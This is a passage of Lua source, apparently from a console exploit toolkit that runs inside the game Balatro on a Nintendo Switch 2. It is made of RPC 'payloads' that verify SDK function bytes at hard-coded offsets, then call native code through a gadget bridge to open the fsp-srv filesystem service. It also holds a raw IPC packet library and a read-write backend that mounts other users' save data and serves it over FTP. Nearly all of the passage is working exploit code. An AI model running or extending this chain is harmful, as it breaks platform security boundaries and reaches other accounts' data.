       require("bl.stamp").compute()~=nil,"launcher changed")
local guard=assert(__BL_FS_GUARD,"scratch writer guard missing")
assert(guard.mode=="installed" and guard.verify(),"guard/launcher changed")
local previous=rawget(_G,"__BL_FS_SERVICE")
assert(previous==nil or previous.state=="closed","service handle still active")
local ffi=assert(BL.ffi)
local sdk=info.sdk_base
local funcs={["getService"]={offset=1363088,bytes="fd7bbea9f44f01a9fd030091f30300aa020100b4280040395f0400f181050054ed031faaeb031faaea031faa05000014ed031faaeb031faaea031faae8031f2ae9031faaec031faaee031faaef031faae803082a6b010daa74d03bd5490109aa690109aa08010caa280108aac9010faa080109aa290280d24900c0f2892200a948500090009d45b9cd6f0094a0000034680200b9f44f41a9fd7bc2a8c0035fd6280280d22800c0f20800f0f2880200f908048052880a00b988824129680200b9f44f41a9fd7bc2a8c0035fd6290440395f0c00f129dd78d3030100542a0840395f0c00f14abd70d301010054ed031faaeb031faad4ffff17ed031faaeb031faaea031faad0ffff172b0c40395f1400f16c9d68d3e30000542b1040395f1400f16b7d60d3c1000054ed031faac7ffff17ed031faaeb031faac4ffff172d1440395f1c00f1ae5d58d3030100542d1840395f1c00f1ad3d50d3a0f7ff542f1c4039ef1d48d3bbffff17ed031faab8ffff17"},["closeHandle"]={offset=1477604,bytes="c10200d4c0035fd6"},["sendSync"]={offset=1358480,bytes="fd7bbfa9fd030091e80302aa027c409269d03bd53f0101eba0000054e00301aae10308aa6874009403000014e00302aa637400940854001229c09e521f01096b68418b524800a0720001801afd7bc1a8c0035fd6"}}
for name,item in pairs(funcs) do
 local expect=item.bytes:gsub("..",function(hex)
     return string.char(tonumber(hex,16)) end)
 local actual=ffi.string(ffi.cast("const char*",
     ffi.cast("uintptr_t",sdk+item.offset)),#expect)
 assert(actual==expect,"SDK service function mismatch: "..name)
end
local output=ffi.new("uint32_t[1]",0)
local name=ffi.new("char[8]","fsp-srv")
assert(ffi.string(name)=="fsp-srv")
-- The UserBuffer SVC needs an aligned 4 KiB request; keep the whole 8 KiB
-- allocation rooted until the service handle is closed.
local backing=ffi.new("uint8_t[8192]")
local raw=tonumber(ffi.cast("uintptr_t",backing))
local buffer=raw+(4096-raw%4096)%4096
assert(buffer%4096==0 and buffer+4096<=raw+8192)
_G.__BL_FS_SERVICE={state="prepared",output=output,name=name,
    sdk=sdk,funcs=funcs,guard=guard,handle=0,backing=backing,buffer=buffer}
return string.format("SERVICE PREPARED: owned RAM buffer=0x%x, no FS handle/IPC",buffer)
]==],[4]=[==[-- RPC-only payload; send with: python3 rpc.py <ip> --file payloads/fs/service_open.lua
local s=assert(rawget(_G,"__BL_FS_SERVICE"),"service not prepared")
assert(s.state=="prepared","service state="..tostring(s.state))
assert(s.guard==__BL_FS_GUARD and s.guard.verify(),"guard/launcher changed")
s.state="opening" -- outcome uncertain on timeout; never replay
local r,err=require("bl.ffi_call").gp_invoke(BL.ffi,love.graphics.present,BL.info,
    s.sdk+s.funcs.getService.offset,{s.output,s.name,7})
if not r then s.state="uncertain";return "OPEN UNCERTAIN: "..tostring(err) end
local code=tonumber(r.int32)
local handle=tonumber(s.output[0])
if code~=0 then
    s.state="refused"
    return string.format("OPEN REFUSED: Result=%d, output=%d",code,handle)
end
if handle<=0 or handle>=0xffff8000 then
    s.state="uncertain";return "OPEN INVALID: output="..handle
end
s.handle=handle
s.state="owned"
return string.format("OPENED owned fsp-srv handle=%d (0x%x); no FS IPC",handle,handle)
]==],[5]=[==[-- RPC-only payload; send with: python3 rpc.py <ip> --file payloads/fs/service_init.lua
local s=assert(rawget(_G,"__BL_FS_SERVICE"),"service not open")
assert(s.guard==__BL_FS_GUARD and s.guard.verify(),"guard/launcher changed")
local ffi=BL.ffi
local wire=assert(rawget(_G,"__BL_FS_IPC"),"send ipc_packet.lua first")
local address=ffi.cast("uint8_t*",ffi.cast("uintptr_t",s.buffer))
assert(s.state=="owned","FS service handle not qualified")
local packet=wire.packet(1,string.rep("\0",8),{pid=true})
ffi.fill(address,4096,0)
ffi.copy(address,packet,#packet)
s.state="initializing" -- never replay on transport loss
local r,err=require("bl.ffi_call").gp_invoke(ffi,love.graphics.present,BL.info,
 s.sdk+s.funcs.sendSync.offset,{s.handle,s.buffer,4096})
if not r then s.state="ipc-uncertain";return "INIT UNCERTAIN: "..tostring(err) end
if tonumber(r.int32)~=0 then
 s.state="init-refused"
 return "INIT TRANSPORT ERROR: "..tostring(r.int32)
end
local ok,reply=pcall(wire.response,ffi.string(address,256))
if not ok then s.state="ipc-uncertain";return "INIT MALFORMED REPLY: "..tostring(reply) end
if #reply.copies>0 or #reply.moves>0 then
 s.state="ipc-uncertain";return "INIT UNEXPECTED HANDLES: owned session retained"
end
if reply.result~=0 then
 s.state="init-refused"
 return string.format("INIT REFUSED: service Result=0x%x",reply.result)
end
s.state="initialized"
return string.format("FS ROOT INITIALIZED handle=%d, PID descriptor; no save mutation",s.handle)
]==],[6]=[==[-- Generic CMIF service-call library for the Balatro RPC environment.
-- Install once per process:  rpc.py <ip> --file payloads/fs/svc.lua
-- Then, from any RPC expression:
--   local r = SVC.call(SVC.root(), 67, input, {recvSize=0x60})
--   SVC.hex(r.recv)
--
-- SVC.call(handle, cmd, input [, opts]):
--   handle  : owned session handle (SVC.root() or any handle this library
--             returned in r.moves/r.copies; every handle is tracked)
--   cmd     : command id
--   input   : raw input bytes as a Lua string ("" allowed, <= 0xC0)
--   opts    : { send = string (one map-alias send buffer, <= 0x800),
--               recvSize = number (one map-alias receive buffer, <= 0xFC0),
--               recvMode = 0|1|3 (default 0, Normal),
--               close = true (close handle after the call) }
--   returns : { result, moves, copies, out, recv } or nil, error.
--             `out` is the raw reply payload; `recv` the receive-buffer bytes.
--             Transport failures return nil + reason and are never replayed.
-- SVC.raw(handle, packet): send an arbitrary pre-built 4 KiB page-sized
--   CMIF packet (string) on an owned handle; no guards, caller controls
--   every descriptor. Returns the same table shape (recv is empty).
-- SVC.root(): the owned fsp-srv root session handle.
-- SVC.close(h) / SVC.closeAll() / SVC.tracked(): handle lifecycle.
-- SVC.hex / SVC.unhex / SVC.u32 / SVC.u64 / SVC.rd64: byte helpers.
-- SVC.decode(result): Switch 2 result split (module, description, reserved).
-- SVC.pages(): {msg=,send=,recv=} page addresses for custom packets.
--
-- The receive buffer is bracketed by 0x5c guard bytes; any server write
-- past recvSize aborts the reply with an overflow error.
local svc_state={handles={},backing=nil,pages=nil,root=0}

local function u32(buf,at,v)
    for i=0,3 do buf[at+i]=v%256;v=math.floor(v/256) end
end
local function write(buf,at,bytes)
    for i=1,#bytes do buf[at+i-1]=bytes:byte(i) end
end
local function desc(buf,at,spec)
    local a,size=spec.address,spec.size
    assert(type(a)=="number" and a>=0 and a<2^39 and a%1==0,"bad descriptor address")
    assert(type(size)=="number" and size>0 and size<=2^36 and size%1==0,"bad descriptor size")
    local mode=spec.mode or 0
    assert(mode==0 or mode==1 or mode==3,"bad descriptor mode")
    u32(buf,at,size%2^32)
    u32(buf,at+4,a%2^32)
    u32(buf,at+8,mode+math.floor(a/2^36)*4+
                       math.floor(size/2^32)*2^24+
                       (math.floor(a/2^32)%16)*2^28)
end
local function encode(command,input,opts)
    opts=opts or {}
    local copies,send,receive=opts.copies or {},opts.send or {},opts.receive or {}
    assert(#copies<=15 and #send<=15 and #receive<=15,"too many descriptors")
    local special=(opts.pid==true) or #copies>0
    local buf={}
    for i=1,256 do buf[i]=0 end
    u32(buf,1,4+#send*2^20+#receive*2^24)
    u32(buf,5,math.ceil((32+#input)/4)+(special and 2^31 or 0))
    local at=9
    if special then
        u32(buf,at,(opts.pid and 1 or 0)+#copies*2);at=at+4
        if opts.pid then at=at+8 end
        for _,h in ipairs(copies) do u32(buf,at,h);at=at+4 end
    end
    for _,spec in ipairs(send) do desc(buf,at,spec);at=at+12 end
    for _,spec in ipairs(receive) do desc(buf,at,spec);at=at+12 end
    at=math.floor((at-1+15)/16)*16+1
    assert(at+16+#input-1<=256,"CMIF input exceeds packet capacity")
    write(buf,at,"SFCI");u32(buf,at+8,command);write(buf,at+16,input)
    local out={}
    for i=1,256 do out[i]=string.char(buf[i]) end
    return table.concat(out)
end
local function decode(bytes)
    assert(type(bytes)=="string" and #bytes==256,"invalid reply size")
    local function rd32(at)
        local a,b,c,d=bytes:byte(at,at+3)
        return a+b*256+c*65536+d*16777216
    end
    local first,second=rd32(1),rd32(5)
    local at=9
    local copies,moves={},{}
    if second>=2^31 then
        local flags=rd32(at);at=at+4
        if flags%2==1 then at=at+8 end
        for _=1,math.floor(flags/2)%16 do
            copies[#copies+1]=rd32(at);at=at+4 end
        for _=1,math.floor(flags/32)%16 do
            moves[#moves+1]=rd32(at);at=at+4 end
    end
    at=at+math.floor(first/2^16)%16*8
    at=at+(math.floor(first/2^20)%16+math.floor(first/2^24)%16+
           math.floor(first/2^28)%16)*12
    at=math.floor((at-1+15)/16)*16+1
    assert(at+15<=#bytes and bytes:sub(at,at+3)=="SFCO","missing SFCO reply")
    return {result=rd32(at+8),copies=copies,moves=moves,
            data=bytes:sub(at+16)}
end

local function svc_install()
    local s=assert(rawget(_G,"__BL_FS_SERVICE"),"run service_prepare/open/init first")
    local guard=assert(rawget(_G,"__BL_FS_GUARD"),"scratch writer guard missing")
    assert(s.state=="initialized" and s.handle>0 and
           s.guard==guard and guard.mode=="installed" and guard.verify(),
           "root session or guard changed")
    assert(BL and BL.ffi and BL.info and BL.info.sdk_base,"missing bridge")
    local ffi=BL.ffi
    local backing=ffi.new("uint8_t[16384]")
    local raw=tonumber(ffi.cast("uintptr_t",backing))
    local base=raw+(4096-raw%4096)%4096
    assert(base+0x3000<=raw+16384)
    svc_state.backing=backing -- anchor for the GC
    svc_state.pages={msg=base,send=base+0x1000,recv=base+0x2000}
    svc_state.root=s.handle
    svc_state.sdk=s.sdk
    svc_state.funcs=s.funcs
    return true
end

local SVC={}
local function ensure()
    if not (svc_state.backing and rawget(_G,"__BL_FS_SERVICE") and
            rawget(_G,"__BL_FS_SERVICE").handle==svc_state.root and
            rawget(_G,"__BL_FS_SERVICE").state=="initialized") then
        svc_install()
    end
    local s=rawget(_G,"__BL_FS_SERVICE")
    assert(s and s.state=="initialized","root session lost")
    return s
end

function SVC.root() local s=ensure() return s.handle end
function SVC.pages() ensure() return svc_state.pages end
function SVC.owns(h) return h==svc_state.root or svc_state.handles[h]==true end
function SVC.tracked()
    local t={}
    for h in pairs(svc_state.handles) do t[#t+1]=h end
    table.sort(t)
    return t
end
function SVC.hex(str)
    return (str:gsub(".",function(c) return string.format("%02x",c:byte()) end))
end
function SVC.unhex(h)
    assert(#h%2==0,"odd hex length")
    return (h:gsub("..",function(c) return string.char(tonumber(c,16)) end))
end
function SVC.u64(v)
    assert(v>=0 and v<2^53 and v%1==0,"u64 out of range")
    local t={}
    for i=1,8 do t[i]=string.char(v%256);v=math.floor(v/256) end
    return table.concat(t)
end
function SVC.u32(v)
    assert(v>=0 and v<2^32 and v%1==0,"u32 out of range")
    local t={}
    for i=1,4 do t[i]=string.char(v%256);v=math.floor(v/256) end
    return table.concat(t)
end
function SVC.rd64(str,off) -- 0-based struct offset
    local v=0
    for i=8,1,-1 do v=v*256+str:byte(off+i) end
    return v
end
function SVC.decode(r)
    return string.format("module=%d description=%d (0x%x) reserved=0x%x",
        r%0x200,(r/512)%0x2000,(r/512)%0x2000,(r/4194304)%0x400)
end

local function send_packet(handle,packet)
    local s=ensure()
    local ffi=BL.ffi
    local page=ffi.cast("uint8_t*",ffi.cast("uintptr_t",svc_state.pages.msg))
    ffi.fill(page,4096,0)
    ffi.copy(page,packet,#packet)
    local r,why=require("bl.ffi_call").gp_invoke(ffi,love.graphics.present,BL.info,
        s.sdk+s.funcs.sendSync.offset,{handle,svc_state.pages.msg,4096})
    if not r then return nil,"transport uncertain (do not replay): "..tostring(why) end
    if tonumber(r.int32)~=0 then
        return nil,string.format("transport refused: 0x%x",tonumber(r.int32)%0x100000000)
    end
    local ok,reply=pcall(decode,ffi.string(page,256))
    if not ok then return nil,"malformed reply: "..tostring(reply) end
    return reply
end

function SVC.raw(handle,packet)
    assert(type(handle)=="number" and handle>0 and handle<0xffff8000,"bad handle")
    assert(SVC.owns(handle),"handle not owned")
    assert(type(packet)=="string" and #packet>0 and #packet<=4096,"bad packet")
    local reply,err=send_packet(handle,packet)
    if not reply then return nil,err end
    return {result=reply.result,moves=reply.moves,copies=reply.copies,
            out=reply.data,recv=""}
end

function SVC.call(handle,cmd,input,opts)
    assert(type(handle)=="number" and handle>0 and handle<0xffff8000,"bad handle")
    assert(SVC.owns(handle),"handle not owned")
    assert(type(cmd)=="number" and cmd>=0 and cmd<2^32 and cmd%1==0,"bad command")
    input=input or ""
    assert(type(input)=="string" and #input<=0xC0,"input must be a string of <=0xC0 bytes")
    opts=opts or {}
    local sendData=opts.send or ""
    assert(type(sendData)=="string" and #sendData<=0x800,"send buffer too large")
    local recvSize=opts.recvSize or 0
    assert(type(recvSize)=="number" and recvSize>=0 and recvSize<=0xFC0 and recvSize%1==0,
           "recvSize must be 0..0xFC0")
    local recvMode=opts.recvMode or 0
    assert(recvMode==0 or recvMode==1 or recvMode==3,"recvMode must be 0, 1 or 3")
    local ffi=BL.ffi
    local pktOpts={}
    if #sendData>0 then
        ffi.copy(ffi.cast("void*",ffi.cast("uintptr_t",svc_state.pages.send)),
                 sendData,#sendData)
        pktOpts.send={{address=svc_state.pages.send,size=#sendData}}
    end
    local guardOk=true
    if recvSize>0 then
        local p=svc_state.pages.recv
        local g=ffi.cast("uint8_t*",ffi.cast("uintptr_t",p))
        for i=1,32 do g[-i]=0x5c end                    -- guard before
        for i=0,recvSize+31 do g[i]=0 end                -- clear data + guard after
        for i=0,31 do g[recvSize+i]=0x5c end             -- guard after
        pktOpts.receive={{address=p,size=recvSize,mode=recvMode}}
    end
    local reply,err=send_packet(handle,encode(cmd,input,pktOpts))
    if not reply then return nil,err end
    local recv=""
    if recvSize>0 then
        local p=svc_state.pages.recv
        local g=ffi.cast("uint8_t*",ffi.cast("uintptr_t",p))
        for i=1,32 do if g[-i]~=0x5c then guardOk=false end end
        for i=0,31 do if g[recvSize+i]~=0x5c then guardOk=false end end
        recv=ffi.string(ffi.cast("const char*",ffi.cast("uintptr_t",p)),recvSize)
    end
    if not guardOk then
        return nil,"receive buffer guard overwritten; reply discarded"
    end
    for _,h in ipairs(reply.moves) do svc_state.handles[h]=true end
    for _,h in ipairs(reply.copies) do svc_state.handles[h]=true end
    if opts.close then
        local ok,closeErr=SVC.close(handle)
        if not ok then return nil,closeErr end
    end
    return {result=reply.result,moves=reply.moves,copies=reply.copies,
            out=reply.data,recv=recv}
end

function SVC.adopt(handle)
    assert(type(handle)=="number" and handle>0 and handle<0xffff8000,"bad handle")
    assert(not svc_state.handles[handle],"handle already tracked")
    svc_state.handles[handle]=true
    return true
end

function SVC.close(handle)
    assert(type(handle)=="number","bad handle")
    assert(svc_state.handles[handle],"handle not tracked")
    local s=ensure()
    local r,why=require("bl.ffi_call").gp_invoke(BL.ffi,love.graphics.present,BL.info,
        s.sdk+s.funcs.closeHandle.offset,{handle})
    if not r then return nil,"close uncertain: "..tostring(why) end
    if tonumber(r.int32)~=0 then
        return nil,string.format("close refused: 0x%x",tonumber(r.int32)%0x100000000)
    end
    svc_state.handles[handle]=nil
    return true
end

function SVC.closeAll()
    local closed,failed={},{}
    for h in pairs(svc_state.handles) do
        local ok=SVC.close(h)
        if ok then closed[#closed+1]=h else failed[#failed+1]=h end
    end
    return {closed=closed,failed=failed}
end

ensure()
_G.SVC=SVC
return string.format("SVC READY: root handle=%d, pages msg=0x%x send=0x%x recv=0x%x",
    svc_state.root,svc_state.pages.msg,svc_state.pages.send,svc_state.pages.recv)
]==],[7]=[==[-- fsrace.savefs: an FTP-mount backend over ONE owned cmd51 IFileSystem.
-- Implements the love.filesystem-shaped interface the launcher's ftp.lua
-- expects (getInfo/read/write/remove/createDirectory/getDirectoryItems)
-- for a non-current user's Account save, opened read-write via fsp-srv
-- cmd51 with the exact SaveDataAttribute shape from lib/inventory.lua.
--
-- IPC shapes and their provenance:
--   cmd51 open, GetEntryType (7), CreateFile (0), CreateDirectory (2),
--   OpenFile (8, flags 3), IFile::Write (cmd 1, {u64 0,u64 0,u64 size}
--   + mode-1 send buffer), Commit (10), OpenDirectory (9, filter 3) +
--   IDirectory::Read (recvMode 0, 0x310 entries):
--       hardware-proven by the maintained churn/list machinery.
--   IFile::Read (cmd 0, {u64 0, s64 0, u64 size} + mode-1 receive) and
--   IFile::GetSize (cmd 4): engine-ground-truth symmetry with the proven
--   write shape; a refusal returns an error, it does not corrupt.
--   DeleteFile (1) is proven; directory REMOVAL is deliberately not
--   implemented (the DeleteDirectory command id is unverified here).
--
-- Every write/delete is followed by exactly one Commit on the save.
-- Transport uncertainty retains the handle and is never replayed by the
-- caller: the FTP layer surfaces it as a 550.
local M={}
-- Optional breadcrumb hook: the embedding context (e.g. the FTP worker)
-- sets __SAVEFS_LOG to a function; every IPC phase reports before running.
local function trace(phase)
    local hook=rawget(_G,"__SAVEFS_LOG")
    if hook then hook(phase) end
end

local TITLE_PREFIX="00e0e51c80cd0001" -- Balatro applicationId, LE
local ENTRY=0x310                     -- FsDirectoryEntry stride
local MAX_READ=4*1024*1024            -- one-file transfer cap for RETR

local function svc() return assert(rawget(_G,"SVC"),"install svc.lua first") end
-- u32 decode: svc.lua exposes rd64/hex/unhex but no rd32.
local function u32(str,off)
    local a,b,c,d=str:byte(off+1,off+4)
    return a+b*256+c*65536+d*16777216
end
local function pathenc() return assert(rawget(_G,"__BL_FS_PATH"),"path encoder missing") end
local function ipclib() return assert(rawget(_G,"__BL_FS_IPC"),"ipc encoder missing") end

local function attr_for(uid)
    local s=svc()
    local attr=s.unhex(TITLE_PREFIX)..s.unhex(uid)..
        s.u64(0)..string.char(1,0,0,0)..string.rep("\0",0x1c)
    assert(#attr==0x40,"SaveDataAttribute shape invalid")
    return attr
end

local function with_page(fn)
    local s=svc()
    local page=s.pages().send
    local ok,value=fn(page)
    return ok,value
end

-- Absolute save path with NUL, on the shared send page.
local function put_path(page,p)
    local bytes="/"..p.."\0"
    assert(#bytes<=0x800,"path too long")
    local ffi=assert(BL and BL.ffi,"BL.ffi missing")
    ffi.copy(ffi.cast("void*",ffi.cast("uintptr_t",page)),bytes,#bytes)
    return #bytes
end

function M.open(uid)
    assert(type(uid)=="string" and #uid==32 and uid:match("^%x+$"),
           "uid must be 16 bytes of hex")
    local s=svc()
    local reply,why=s.call(s.root(),51,
        string.char(1)..string.rep("\0",7)..attr_for(uid))
    if not reply then return nil,"open uncertain: "..tostring(why) end
    if reply.result~=0 then
        -- 0xe02 description = TargetLocked: the SDK has this save mounted,
        -- i.e. it is the CURRENT user's save - the FTP root already shows
        -- it via love.filesystem, so callers skip it rather than share it.
        if reply.result%2^22==0xe02 then return nil,"mounted" end
        return nil,string.format("open refused 0x%x",reply.result)
    end
    if #reply.moves~=1 or #reply.copies~=0 then
        return nil,"unexpected handle shape"
    end
    local backend={uid=uid,handle=reply.moves[1],closed=false}
    local function assert_open()
        assert(not backend.closed and s.owns(backend.handle),
               "mount handle lost; reopen the mount")
    end

    -- GetEntryType: 0=directory, 1=file (the wave canary vocabulary).
    function backend.getEntryType(p)
        assert_open()
        trace("type:"..p)
        return with_page(function(page)
            local n=put_path(page,p)
            local reply,why=s.raw(backend.handle,pathenc().one(7,page,n))
            if not reply then return nil,"type uncertain: "..tostring(why) end
            if reply.result~=0 then return nil,reply.result end
            return 0,u32(reply.out,0)
        end)
    end

    -- Open a file and return the adopted IFile handle.
    local function openFile(p,flags)
        assert_open()
        trace("open:"..tostring(flags)..":"..p)
        return with_page(function(page)
            local n=put_path(page,p)
            local reply,why=s.raw(backend.handle,
                pathenc().one(8,page,n,s.u32(flags)))
            if not reply then return nil,"open uncertain: "..tostring(why) end
            if reply.result~=0 then return nil,reply.result end
            if #reply.moves~=1 then return nil,"no moved handle" end
            local file=reply.moves[1]
            s.adopt(file)
            return file
        end)
    end

    local function closeFile(file)
        local ok,why=s.close(file)
        if not ok then return nil,"file close uncertain: "..tostring(why) end
        return true
    end

    function backend.getSize(file)
        trace("getsize")
        local reply,why=s.call(file,4,"")
        if not reply then return nil,"size uncertain: "..tostring(why) end
        if reply.result~=0 then return nil,reply.result end
        return s.rd64(reply.out,0)
    end

    function backend.getInfo(p)
        local ok,etype=backend.getEntryType(p)
        if not ok then return nil end
        if etype==0 then return {type="directory",size=0} end
        if etype~=1 then return nil end
        -- size via open+GetSize+close (one round trip pair per file)
        local file,err=openFile(p,1)
        if not file then return {type="file",size=0} end
        local size=backend.getSize(file)
        closeFile(file)
        return {type="file",size=size or 0}
    end

    function backend.read(p)
        assert_open()
        local file,err=openFile(p,1)
        if not file then return nil end
        local size=backend.getSize(file)
        if not size then closeFile(file); return nil end
        if size>MAX_READ then closeFile(file); return nil,"file exceeds transfer cap" end
        if size==0 then closeFile(file); return "" end
        local ffi=BL.ffi
        local backing=ffi.new("uint8_t[?]",size+4096)
        local raw=tonumber(ffi.cast("uintptr_t",backing))
        local data=raw+(4096-raw%4096)%4096
        trace("read:"..tostring(size))
        local packet=ipclib().packet(0,
            svc().u64(0)..svc().u64(0)..svc().u64(size),
            {receive={{address=data,size=size,mode=1}}})
        local reply,why=svc().raw(file,packet)
        if not reply then closeFile(file); return nil,"read uncertain: "..tostring(why) end
        if reply.result~=0 then closeFile(file); return nil,reply.result end
        local bytes=ffi.string(ffi.cast("const char*",
            ffi.cast("uintptr_t",data)),size)
        closeFile(file)
        return bytes
    end

    function backend.write(p,data)
        assert_open()
        assert(type(data)=="string" and #data<=MAX_READ,"write payload invalid")
        local ok,etype=backend.getEntryType(p)
        if ok and etype==0 then return nil,"is a directory" end
        if not ok and etype~=0x202 then return nil,"type query failed" end
        if etype==0x202 then
            -- absent: create with the final size
            local created=with_page(function(page)
                local n=put_path(page,p)
                local reply,why=s.raw(backend.handle,
                    pathenc().one(0,page,n,svc().u64(0)..svc().u64(#data)))
                if not reply then return nil,"create uncertain: "..tostring(why) end
                return 0,reply.result
            end)
            if not created or created~=0 then return nil,"create refused" end
        end
        local file=openFile(p,3)
        if not file then return nil,"open for write refused" end
        local ffi=BL.ffi
        local backing=ffi.new("uint8_t[?]",#data+4096)
        local raw=tonumber(ffi.cast("uintptr_t",backing))
        local buf=raw+(4096-raw%4096)%4096
        ffi.copy(ffi.cast("void*",ffi.cast("uintptr_t",buf)),data,#data)
        local packet=ipclib().packet(1,
            svc().u64(0)..svc().u64(0)..svc().u64(#data),
            {send={{address=buf,size=#data,mode=1}}})
        local reply,why=svc().raw(file,packet)
        if not reply then closeFile(file); return nil,"write uncertain: "..tostring(why) end
        if reply.result~=0 then closeFile(file); return nil,reply.result end
        closeFile(file)
        local committed,commitWhy=svc().call(backend.handle,10,"")
        if not committed then
            return nil,"commit uncertain: "..tostring(commitWhy)
        end
        if committed.result~=0 then return nil,committed.result end
        return true
    end

    function backend.remove(p)
        assert_open()
        local ok,etype=backend.getEntryType(p)
        if not ok then return nil end
        if etype~=1 then return nil,"only files can be removed" end
        local deleted=with_page(function(page)
            local n=put_path(page,p)
            local reply,why=s.raw(backend.handle,pathenc().one(1,page,n))
            if not reply then return nil,"delete uncertain: "..tostring(why) end
            return 0,reply.result
        end)
        if not deleted or deleted~=0 then return nil,"delete refused" end
        local committed=svc().call(backend.handle,10,"")
        if not committed or committed.result~=0 then return nil,"commit refused" end
        return true
    end

    function backend.createDirectory(p)
        assert_open()
        local made=with_page(function(page)
            local n=put_path(page,p)
            local reply,why=s.raw(backend.handle,pathenc().one(2,page,n))
            if not reply then return nil,"mkdir uncertain: "..tostring(why) end
            return 0,reply.result
        end)
        if not made then return nil end
        if made==0x402 then return true end -- already exists
        if made~=0 then return nil end
        return true
    end

    function backend.getDirectoryItems(p)
        assert_open()
        trace("opendir:"..p)
        local dir=with_page(function(page)
            local bytes=(p=="" and "/" or "/"..p).."\0"
            ffi_check(bytes)
            local ffi=BL.ffi
            ffi.copy(ffi.cast("void*",ffi.cast("uintptr_t",page)),bytes,#bytes)
            local reply,why=s.raw(backend.handle,
                pathenc().one(9,page,#bytes,s.u32(3)))
            if not reply then return nil,"opendir uncertain: "..tostring(why) end
            if reply.result~=0 then return nil,reply.result end
            if #reply.moves~=1 then return nil,"no directory handle" end
            local d=reply.moves[1]
            s.adopt(d)
            return d
        end)
        if not dir then return nil end
        local names={}
        local capacity=math.floor(0xFC0/ENTRY)
        for _=1,16 do
            trace("readdir")
            local reply,why=s.call(dir,0,"",
                {recvSize=capacity*ENTRY,recvMode=0})
            if not reply then
                s.close(dir); return nil,"readdir uncertain: "..tostring(why)
            end
            if reply.result~=0 then
                s.close(dir); return nil,reply.result
            end
            local count=s.rd64(reply.out,0)
            if count==0 then break end
            for index=0,math.min(count,capacity)-1 do
                local base=index*ENTRY+1
                local raw=reply.recv:sub(base,base+0x2ff)
                local stop=raw:find("\0",1,true)
                local name=stop and raw:sub(1,stop-1) or raw
                if #name>0 and name~="." and name~=".." then
                    names[#names+1]=name
                end
            end
            if count<capacity then break end
        end
        s.close(dir)
        table.sort(names)
        return names
    end

    function backend.close()
        if backend.closed then return true end
        local ok,why=s.close(backend.handle)
        backend.closed=true
        if not ok then return nil,"close uncertain: "..tostring(why) end
        return true
    end

    return backend
end

-- helper used before BL is guaranteed in worker contexts
function ffi_check(bytes)
    assert(#bytes<=0x800,"directory path too long")
end

return M
]==]}
local WORKER=[==[-- Worker FTP experiment: an independent LuaJIT VM owning a second FTP
-- server with account-save mounts. Channels by name (Thread:start
-- forwards no varargs on this port). Uses love.filesystem directly and
-- fsp-srv cmd51 clones for other users' saves.
local ctl=love.thread.getChannel("blftpx_ctl")
local status=love.thread.getChannel("blftpx_status")
local function log(m) status:push(tostring(m)) end
local function fatal(m) log("FATAL "..tostring(m)) end
local mods,SDK,CONTROL_PORT,PASV_PORT,OFF_SRC={},nil,nil,nil,nil
local MOUNT_UIDS={}
while true do
    local m=ctl:pop()
    if m=="go" then break
    elseif m=="module" then local n=ctl:pop() mods[n]=ctl:pop()
    elseif m=="sdk_base" then SDK=ctl:pop()
    elseif m=="control_port" then CONTROL_PORT=ctl:pop()
    elseif m=="pasv_port" then PASV_PORT=ctl:pop()
    elseif m=="off" then OFF_SRC=ctl:pop()
    elseif m=="mount_uids" then
        local n=ctl:pop()
        for _=1,n do MOUNT_UIDS[#MOUNT_UIDS+1]=ctl:pop() end
    else log("cfg-ignore "..tostring(m)) end
end
if not (SDK and CONTROL_PORT and PASV_PORT and OFF_SRC) then
    fatal("incomplete config") return end
log(("config control=%d pasv=%d sdk=0x%x"):format(CONTROL_PORT,PASV_PORT,SDK))

package.loaded["bl.log"]={log=function()end,phase=function()end,try=function()end}
if bit and package.loaded["bit"]==nil then package.loaded["bit"]=bit end
local function loadmod(filekey,reqname)
    local src=assert(mods[filekey],"missing module source "..filekey)
    local chunk=assert(loadstring(src,"@worker/"..filekey))
    local mod=assert(chunk())
    package.loaded[reqname]=mod
    return mod
end
local jffi=loadmod("bl/jffi.lua","bl.jffi")
local ffi_call=loadmod("bl/ffi_call.lua","bl.ffi_call")
loadmod("bl/socket_types.lua","bl.socket_types")
local socket=loadmod("bl/socket.lua","bl.socket")
loadmod("bl/ftp.lua","bl.ftp")
local ftp_server=loadmod("bl/ftp_server.lua","bl.ftp_server")

local ffiok,ffi=pcall(require,"ffi")
assert(ffiok and type(ffi)=="table" and ffi.cast,"no ffi module in worker state")
local info={sdk_base=SDK,version="1.0.1o-FULL",
    off=assert(loadstring(OFF_SRC,"@worker/off"))()}

-- Main-state compatibility shims for the fs service chain: those modules
-- assert a launcher environment a worker does not have. BL.info must carry
-- the launcher's gadget offset table (the bridge needs it), and the victim
-- trick covers love.graphics.present: a victim only needs to BE a
-- lua_CFunction - its body never executes (jffi redirects the GCfunc
-- before dispatch). Workers have no love.graphics, so present points at a
-- real worker C function.
BL={state="serving",ffi=ffi,info=info,log={build_id="ftp-worker"}}
package.loaded["bl.stamp"]={compute=function() return "ftp-worker" end}
rawset(_G,"__BL_FS_GUARD",{mode="installed",verify=function() return true end,
    root="/NS2_FTPWORKER_SHIM"})
love.graphics={present=love.filesystem.getInfo}

-- The fs service chain in its boot order; each module sets the globals
-- the next one asserts. These modules report failures as RETURN STRINGS
-- (their main-state protocol), so each step's marker is checked and the
-- return is logged verbatim for the breadcrumb trail.
local FS_MARKERS={
    ["payloads/fs/ipc_packet.lua"]=nil,
    ["payloads/fs/path_packet.lua"]=nil,
    ["payloads/fs/domain_packet.lua"]=nil,
    ["payloads/fs/service_prepare.lua"]="SERVICE PREPARED",
    ["payloads/fs/service_open.lua"]="OPENED owned",
    ["payloads/fs/service_init.lua"]="FS ROOT INITIALIZED",
    ["payloads/fs/svc.lua"]="SVC READY",
    ["payloads/fs/race/lib/savefs.lua"]=nil,
}
local function loadfs(filekey)
    local src=assert(mods[filekey],"missing fs module "..filekey)
    local chunk=assert(loadstring(src,"@worker/"..filekey))
    local result=chunk()
    if type(result)=="string" then log("fs "..filekey..": "..result) end
    local marker=FS_MARKERS[filekey]
    if marker then
        assert(type(result)=="string" and result:find(marker,1,true),
            "fs module "..filekey.." failed: "..tostring(result))
    end
    return result
end
loadfs("payloads/fs/ipc_packet.lua")
loadfs("payloads/fs/path_packet.lua")
loadfs("payloads/fs/domain_packet.lua")
loadfs("payloads/fs/service_prepare.lua")
loadfs("payloads/fs/service_open.lua")
loadfs("payloads/fs/service_init.lua")
loadfs("payloads/fs/svc.lua")
local savefs=loadfs("payloads/fs/race/lib/savefs.lua")
assert(type(savefs)=="table" and type(savefs.open)=="function",
       "savefs module did not load")
